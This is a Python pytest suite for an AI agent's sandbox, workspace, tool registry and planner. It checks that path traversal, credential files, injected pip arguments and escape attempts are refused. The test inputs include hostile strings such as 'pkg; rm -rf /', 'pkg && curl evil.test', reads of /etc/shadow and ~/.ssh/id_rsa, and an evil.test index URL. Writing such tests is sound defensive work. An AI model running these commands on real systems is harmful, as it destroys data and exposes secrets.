"""
Agent layer tests — sandbox, workspace, tools, planner, executor.

The escape tests (marked `docker`) only run where a Docker daemon is reachable.
They are written to run on the real server, which is the only place they mean
anything — and they are the Phase 4B exit gate. Everything else runs anywhere,
including the single most important behaviour on a box without Docker:

    code execution must be DISABLED, not quietly run on the host.
"""

from __future__ import annotations

import shutil
import subprocess
import sys
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))

from app.agent.sandbox import (  # noqa: E402
    Sandbox,
    SandboxUnavailable,
    _safe_package,
    _safe_rel,
)
from app.agent.tools import build_ffmpeg_argv  # noqa: E402
from app.agent.workspace import (  # noqa: E402
    MAX_FILE_BYTES,
    Workspace,
    WorkspaceError,
    WorkspaceManager,
)


def _docker_ok() -> bool:
    if not shutil.which("docker"):
        return False
    try:
        return subprocess.run(
            ["docker", "info"], capture_output=True, timeout=15
        ).returncode == 0
    except Exception:
        return False


DOCKER = _docker_ok()
docker_only = pytest.mark.skipif(
    not DOCKER,
    reason="no Docker daemon here — these are the Phase 4B exit-gate tests and must "
           "be run on the real server",
)


# ===========================================================================
# WORKSPACE CONTAINMENT
# ===========================================================================


def test_workspace_write_and_read(tmp_path):
    ws = Workspace(tmp_path / "job1", "job1")
    art = ws.write("src/app.py", "print('hi')\n")
    assert art.path == "src/app.py"
    assert ws.read("src/app.py").startswith("print")
    assert ws.file_count() == 1


@pytest.mark.parametrize("bad", [
    "../escape.txt",
    "../../etc/passwd",
    "/etc/passwd",
    "~/.ssh/id_rsa",
    "src/../../out.txt",
    "a/b/../../../c.txt",
])
def test_workspace_refuses_traversal(tmp_path, bad):
    """The function that stops the agent writing outside its own directory."""
    ws = Workspace(tmp_path / "job1", "job1")
    with pytest.raises(WorkspaceError):
        ws.resolve(bad)
    with pytest.raises(WorkspaceError):
        ws.write(bad, "x")
    # and nothing escaped
    assert not (tmp_path / "escape.txt").exists()
    assert not (tmp_path / "out.txt").exists()


def test_workspace_refuses_symlink_escape(tmp_path):
    """A symlink planted inside the workspace must not become a way out."""
    ws = Workspace(tmp_path / "job1", "job1")
    outside = tmp_path / "outside"
    outside.mkdir()
    (ws.root / "link").symlink_to(outside)
    with pytest.raises(WorkspaceError):
        ws.write("link/secret.txt", "data")
    assert not (outside / "secret.txt").exists()


@pytest.mark.parametrize("name", [
    ".env", "id_rsa", "server.pem", "credentials.json", ".npmrc", "key.p12",
])
def test_workspace_refuses_credential_shaped_files(tmp_path, name):
    """
    The workspace gets zipped and downloaded. A generated .env or private key
    inside it is a credential in the wrong place waiting to happen.
    """
    ws = Workspace(tmp_path / "job1", "job1")
    with pytest.raises(WorkspaceError) as ei:
        ws.write(name, "SECRET=1")
    assert "credential-shaped" in str(ei.value)


def test_workspace_enforces_file_size(tmp_path):
    ws = Workspace(tmp_path / "job1", "job1")
    with pytest.raises(WorkspaceError) as ei:
        ws.write("big.bin", "x" * (MAX_FILE_BYTES + 1))
    assert "per-file limit" in str(ei.value)


def test_workspace_package_and_empty_case(tmp_path):
    ws = Workspace(tmp_path / "job1", "job1")
    assert ws.package() is None, "an empty workspace must not produce a zip"

    ws.write("a.txt", "hello")
    ws.write("sub/b.py", "x = 1")
    zp = ws.package()
    assert zp is not None and zp.is_file()
    import zipfile
    with zipfile.ZipFile(zp) as z:
        assert sorted(z.namelist()) == ["a.txt", "sub/b.py"]


def test_workspace_discovers_files_it_did_not_write(tmp_path):
    ws = Workspace(tmp_path / "job1", "job1")
    (ws.root / "made_by_code.png").write_bytes(b"\x89PNG\r\n\x1a\n")
    found = ws.discover_artifacts(step="s1")
    assert [a.path for a in found] == ["made_by_code.png"]
    assert found[0].kind == "image"


def test_workspace_manager_rejects_unusable_job_id(tmp_path):
    mgr = WorkspaceManager(tmp_path)
    with pytest.raises(WorkspaceError):
        mgr.create("../../../etc")
    ws = mgr.create("abc-123")
    assert ws.root.parent == tmp_path.resolve()


# ===========================================================================
# SANDBOX INPUT SANITISING  (no Docker needed)
# ===========================================================================


@pytest.mark.parametrize("bad", ["/etc/passwd", "../x.py", "a/../../b.py", "~/x"])
def test_safe_rel_rejects_escapes(bad):
    with pytest.raises(ValueError):
        _safe_rel(bad)


def test_safe_rel_accepts_normal_paths():
    assert _safe_rel("src/app.py") == "src/app.py"
    assert _safe_rel("test_x.py") == "test_x.py"


@pytest.mark.parametrize("bad", [
    "--index-url=http://evil.test/simple",
    "-r requirements.txt",
    "git+https://github.com/x/y",
    "https://evil.test/pkg.whl",
    "file:///tmp/pkg",
    "./local",
    "pkg; rm -rf /",
    "pkg && curl evil.test",
    "pkg`whoami`",
    "pkg$(id)",
])
def test_safe_package_blocks_non_package_specs(bad):
    """
    A pip argument that is really a flag or a URL changes what pip does, even
    with no shell anywhere in the path.
    """
    with pytest.raises(ValueError):
        _safe_package(bad)


def test_safe_package_accepts_real_specs():
    for good in ("httpx", "fastapi>=0.115,<1.0", "pytest==8.4.2", "ruff~=0.6",
                 "uvicorn[standard]"):
        assert _safe_package(good) == good


# ===========================================================================
# CODE EXECUTION MUST FAIL CLOSED
# ===========================================================================


@pytest.mark.asyncio
async def test_sandbox_unavailable_when_docker_is_missing(tmp_path):
    """
    The single most important behaviour on a host without Docker: refuse, with
    a reason. There must be no fallback that runs the code here.
    """
    sb = Sandbox(docker_bin="/nonexistent/docker")
    st = await sb.probe()
    assert st.available is False
    assert "not installed" in (st.reason or "")
    assert "DISABLED" in (st.reason or "")

    with pytest.raises(SandboxUnavailable):
        sb.require()

    marker = tmp_path / "ran_on_host.txt"
    with pytest.raises(SandboxUnavailable):
        await sb.run_python(tmp_path, f"open({str(marker)!r}, 'w').write('escaped')")
    assert not marker.exists(), "code was executed on the HOST — this must never happen"


@pytest.mark.asyncio
async def test_tool_registry_marks_code_tools_unavailable_without_sandbox(tmp_path):
    """The planner must not be offered a tool that cannot run."""
    from app.agent.tools import ToolRegistry

    class _Stub:
        def __init__(self):
            self.sandbox = Sandbox(docker_bin="/nonexistent/docker")

            class _Media:
                def status(self, cap):
                    return None
            self.media = _Media()

    stub = _Stub()
    await stub.sandbox.probe()
    reg = ToolRegistry(stub)
    avail = reg.availability()

    for name in ("code.run", "pkg.install", "test.run", "media.ffmpeg"):
        assert avail[name]["available"] is False, f"{name} offered without a sandbox"
        assert avail[name]["reason"]
    # the harmless ones still work
    for name in ("fs.write", "fs.read", "fs.list", "llm.ask", "artifact.package"):
        assert avail[name]["available"] is True, name

    offered = {t.name for t in reg.available_tools()}
    assert "code.run" not in offered
    with pytest.raises(SandboxUnavailable):
        reg.get("code.run")


# ===========================================================================
# SANDBOX ESCAPE ATTEMPTS  —  Phase 4B exit gate (needs Docker)
# ===========================================================================


@docker_only
@pytest.mark.asyncio
async def test_sandbox_runs_python(tmp_path):
    sb = Sandbox()
    assert (await sb.probe(pull_if_missing=True)).available
    res = await sb.run_python(tmp_path, "print(2 + 2)")
    assert res.ok, res.summary()
    assert "4" in res.stdout


@docker_only
@pytest.mark.asyncio
async def test_sandbox_cannot_read_etc_shadow(tmp_path):
    sb = Sandbox()
    await sb.probe(pull_if_missing=True)
    res = await sb.run_python(
        tmp_path,
        "open('/etc/shadow').read()",
    )
    assert not res.ok, "the sandbox READ /etc/shadow"
    assert "root:" not in res.stdout


@docker_only
@pytest.mark.asyncio
async def test_sandbox_has_no_network(tmp_path):
    sb = Sandbox()
    await sb.probe(pull_if_missing=True)
    res = await sb.run_python(
        tmp_path,
        "import socket; socket.create_connection(('1.1.1.1', 53), timeout=4)",
    )
    assert not res.ok, "the sandbox reached the network with --network none"


@docker_only
@pytest.mark.asyncio
async def test_sandbox_cannot_write_outside_the_workspace(tmp_path):
    sb = Sandbox()
    await sb.probe(pull_if_missing=True)
    res = await sb.run_python(tmp_path, "open('/escaped.txt','w').write('x')")
    assert not res.ok, "the sandbox wrote to a read-only root filesystem"
    assert not Path("/escaped.txt").exists()


@docker_only
@pytest.mark.asyncio
async def test_sandbox_cannot_see_the_host_filesystem(tmp_path):
    sb = Sandbox()
    await sb.probe(pull_if_missing=True)
    res = await sb.run_python(
        tmp_path,
        "import os; print(sorted(os.listdir('/work')))\n"
        "print('HOSTVISIBLE' if os.path.exists('/home/claude') else 'no host')",
    )
    assert "HOSTVISIBLE" not in res.stdout, "the host filesystem is visible in the sandbox"


@docker_only
@pytest.mark.asyncio
async def test_sandbox_is_not_root(tmp_path):
    sb = Sandbox()
    await sb.probe(pull_if_missing=True)
    res = await sb.run_python(tmp_path, "import os; print(os.getuid())")
    assert res.stdout.strip() != "0", "the sandbox is running as root"


@docker_only
@pytest.mark.asyncio
async def test_sandbox_enforces_timeout(tmp_path):
    sb = Sandbox(default_timeout_s=3.0)
    await sb.probe(pull_if_missing=True)
    res = await sb.run_python(tmp_path, "import time; time.sleep(60)", timeout_s=3.0)
    assert res.timed_out is True
    assert not res.ok


@docker_only
@pytest.mark.asyncio
async def test_sandbox_workspace_is_writable_and_persists(tmp_path):
    sb = Sandbox()
    await sb.probe(pull_if_missing=True)
    res = await sb.run_python(tmp_path, "open('/work/made.txt','w').write('ok')")
    assert res.ok, res.summary()
    assert (tmp_path / "made.txt").read_text() == "ok"


# ===========================================================================
# FFMPEG TEMPLATES
# ===========================================================================


def test_ffmpeg_only_fixed_operations(tmp_path):
    ws = Workspace(tmp_path / "job1", "job1")
    ws.write("a.mp4", "x")
    with pytest.raises(ValueError) as ei:
        build_ffmpeg_argv(ws, "rm -rf /", ["a.mp4"], "out.mp4", {})
    assert "unknown ffmpeg operation" in str(ei.value)


def test_ffmpeg_rejects_inputs_outside_the_workspace(tmp_path):
    """Either exception is a correct refusal; what matters is that it refuses."""
    ws = Workspace(tmp_path / "job1", "job1")
    for bad in ("/etc/passwd", "../../x.mp4", "~/.ssh/id_rsa"):
        with pytest.raises((ValueError, WorkspaceError)):
            build_ffmpeg_argv(ws, "resize", [bad], "out.mp4", {})
    # and the OUTPUT path is contained too
    ws.write("clip.mp4", "x")
    with pytest.raises((ValueError, WorkspaceError)):
        build_ffmpeg_argv(ws, "resize", ["clip.mp4"], "../../escaped.mp4", {})


def test_ffmpeg_builds_expected_argv(tmp_path):
    ws = Workspace(tmp_path / "job1", "job1")
    ws.write("clip.mp4", "x")
    ws.write("voice.wav", "x")

    argv = build_ffmpeg_argv(ws, "mux_audio", ["clip.mp4", "voice.wav"], "final.mp4", {})
    assert argv[0] == "ffmpeg"
    assert "-nostdin" in argv and argv[-1] == "final.mp4"
    assert "clip.mp4" in argv and "voice.wav" in argv

    argv2 = build_ffmpeg_argv(ws, "resize", ["clip.mp4"], "small.mp4",
                              {"width": 640, "height": 360})
    assert "scale=640:360" in argv2


def test_ffmpeg_rejects_absurd_dimensions(tmp_path):
    ws = Workspace(tmp_path / "job1", "job1")
    ws.write("clip.mp4", "x")
    with pytest.raises(ValueError):
        build_ffmpeg_argv(ws, "resize", ["clip.mp4"], "o.mp4",
                          {"width": 99999, "height": 99999})


# ===========================================================================
# PLANNER
# ===========================================================================


def test_complexity_gate_skips_questions():
    """Agent mode must not add a planning inference to a question."""
    from app.agent.planner import needs_plan

    for q in (
        "hello",
        "what is a KV cache?",
        "why does prompt injection matter?",
        "explain how the GPU arbiter works",
        "how does streaming work from a user's point of view",
    ):
        ok, why = needs_plan(q)
        assert ok is False, f"{q!r} should not need a plan ({why})"


def test_complexity_gate_catches_build_requests():
    from app.agent.planner import needs_plan

    for p in (
        "build me a FastAPI todo API with tests",
        "write a python script that rotates logs and package it",
        "make a 15 second video about our new product",
        "create a report file from this data and generate a chart image",
    ):
        ok, why = needs_plan(p)
        assert ok is True, f"{p!r} should need a plan ({why})"


def test_plan_parsing_rejects_bad_plans():
    from app.agent.planner import PlanError, Planner

    parse = Planner._parse
    with pytest.raises(PlanError):
        parse("not json at all", max_steps=10)
    with pytest.raises(PlanError):
        parse('{"steps": []}', max_steps=10)
    with pytest.raises(PlanError):
        parse('{"steps": [{"id":"s1"}]}', max_steps=10)          # no tool
    with pytest.raises(PlanError):
        parse('{"steps":[{"id":"s1","tool":"fs.write","depends_on":["s9"]}]}', max_steps=10)
    with pytest.raises(PlanError) as ei:
        parse('{"steps":[{"id":"s1","tool":"a"},{"id":"s2","tool":"b"},'
              '{"id":"s3","tool":"c"}]}', max_steps=2)
    assert "budget" in str(ei.value)
    with pytest.raises(PlanError):
        parse('{"steps":[{"id":"s1","tool":"a"},{"id":"s1","tool":"b"}]}', max_steps=10)


def test_plan_parsing_accepts_a_good_plan():
    from app.agent.planner import Planner

    plan = Planner._parse(
        """```json
        {"goal":"build a thing","deliverable":"a zip",
         "steps":[
           {"id":"s1","tool":"fs.write","inputs":{"path":"a.py","content":"x=1"},"why":"write it"},
           {"id":"s2","tool":"code.run","inputs":{"path":"a.py"},"depends_on":["s1"],"why":"run it"}
         ],
         "notes":["video is unavailable"]}
        ```""",
        max_steps=10,
    )
    assert plan.goal == "build a thing"
    assert len(plan.steps) == 2
    assert plan.steps[1].depends_on == ["s1"]
    assert plan.notes == ["video is unavailable"]


@pytest.mark.asyncio
async def test_planner_rejects_a_plan_using_an_unavailable_tool(tmp_path):
    """A plan that needs a missing capability is rejected, not attempted."""
    from app.agent.planner import PlanError, Planner
    from app.agent.tools import ToolRegistry

    class _Stub:
        def __init__(self):
            self.sandbox = Sandbox(docker_bin="/nonexistent/docker")

            class _Media:
                def status(self, cap):
                    return None
            self.media = _Media()

    stub = _Stub()
    await stub.sandbox.probe()
    reg = ToolRegistry(stub)
    planner = Planner(stub, reg)

    plan = Planner._parse(
        '{"steps":[{"id":"s1","tool":"code.run","inputs":{"code":"print(1)"}}]}',
        max_steps=10,
    )
    with pytest.raises(PlanError) as ei:
        planner.validate(plan)
    assert "not available" in str(ei.value)

    plan2 = Planner._parse(
        '{"steps":[{"id":"s1","tool":"magic.doEverything","inputs":{}}]}', max_steps=10
    )
    with pytest.raises(PlanError) as ei2:
        planner.validate(plan2)
    assert "does not exist" in str(ei2.value)


def test_tool_input_validation():
    from app.agent.tools import ToolRegistry

    class _Stub:
        def __init__(self):
            self.sandbox = Sandbox(docker_bin="/nonexistent/docker")

            class _Media:
                def status(self, cap):
                    return None
            self.media = _Media()

    reg = ToolRegistry(_Stub())
    tool = reg.tools["fs.write"]

    assert reg.validate_inputs(tool, {"path": "a.py", "content": "x"})["path"] == "a.py"
    with pytest.raises(ValueError) as ei:
        reg.validate_inputs(tool, {"path": "a.py"})
    assert "missing required" in str(ei.value)
    with pytest.raises(ValueError) as ei2:
        reg.validate_inputs(tool, {"path": "a.py", "content": "x", "mode": "w"})
    assert "no input(s) called" in str(ei2.value)


def test_placeholder_substitution_between_steps():
    from app.agent.planner import Executor, Plan, Step
    from app.agent.tools import ToolResult

    s1 = Step(id="s1", tool="llm.ask")
    s1.result = ToolResult(ok=True, summary="", data={"text": "GENERATED SCRIPT"})
    s2 = Step(id="s2", tool="fs.write",
              inputs={"path": "out.py", "content": "{{s1.text}}"})
    plan = Plan(steps=[s1, s2])

    ex = Executor.__new__(Executor)   # no engine needed for substitution
    filled = ex._substitute(plan, s2)
    assert filled["content"] == "GENERATED SCRIPT"
    assert filled["path"] == "out.py"


def test_placeholder_left_alone_when_the_source_has_no_result():
    from app.agent.planner import Executor, Plan, Step

    s1 = Step(id="s1", tool="llm.ask")
    s2 = Step(id="s2", tool="fs.write", inputs={"content": "{{s1.text}}"})
    ex = Executor.__new__(Executor)
    filled = ex._substitute(Plan(steps=[s1, s2]), s2)
    assert filled["content"] == "{{s1.text}}"


def test_outcome_reports_untested_code_honestly(tmp_path):
    """Code that was written but never run must be labelled, not claimed."""
    from app.agent.planner import AgentOutcome, Executor, Plan, Step
    from app.agent.tools import ToolResult

    ws = Workspace(tmp_path / "j", "j")
    ws.write("app.py", "print(1)")

    s1 = Step(id="s1", tool="fs.write", status="done")
    s1.result = ToolResult(ok=True, summary="wrote", artifacts=["app.py"])
    plan = Plan(steps=[s1])
    outcome = AgentOutcome(ok=False, plan=plan, workspace=ws)

    ex = Executor.__new__(Executor)
    ex._finish(plan, outcome, ws)

    assert outcome.untested, "untested code was not flagged"
    assert "never run" in outcome.untested[0]
    assert "NOT fully verified" in outcome.summary


def test_outcome_reports_a_failing_test_as_failing(tmp_path):
    from app.agent.planner import AgentOutcome, Executor, Plan, Step
    from app.agent.tools import ToolResult

    ws = Workspace(tmp_path / "j", "j")
    ws.write("app.py", "x=1")
    s1 = Step(id="s1", tool="fs.write", status="done")
    s1.result = ToolResult(ok=True, summary="ok", artifacts=["app.py"])
    s2 = Step(id="s2", tool="test.run", status="failed")
    s2.result = ToolResult(ok=False, summary="tests FAILED", error="1 failed")
    plan = Plan(steps=[s1, s2])
    outcome = AgentOutcome(ok=False, plan=plan, workspace=ws)

    ex = Executor.__new__(Executor)
    ex._finish(plan, outcome, ws)

    assert outcome.ok is False
    assert any("NOT verified" in u for u in outcome.untested)
    assert any("test.run" in m for m in outcome.manual_steps)
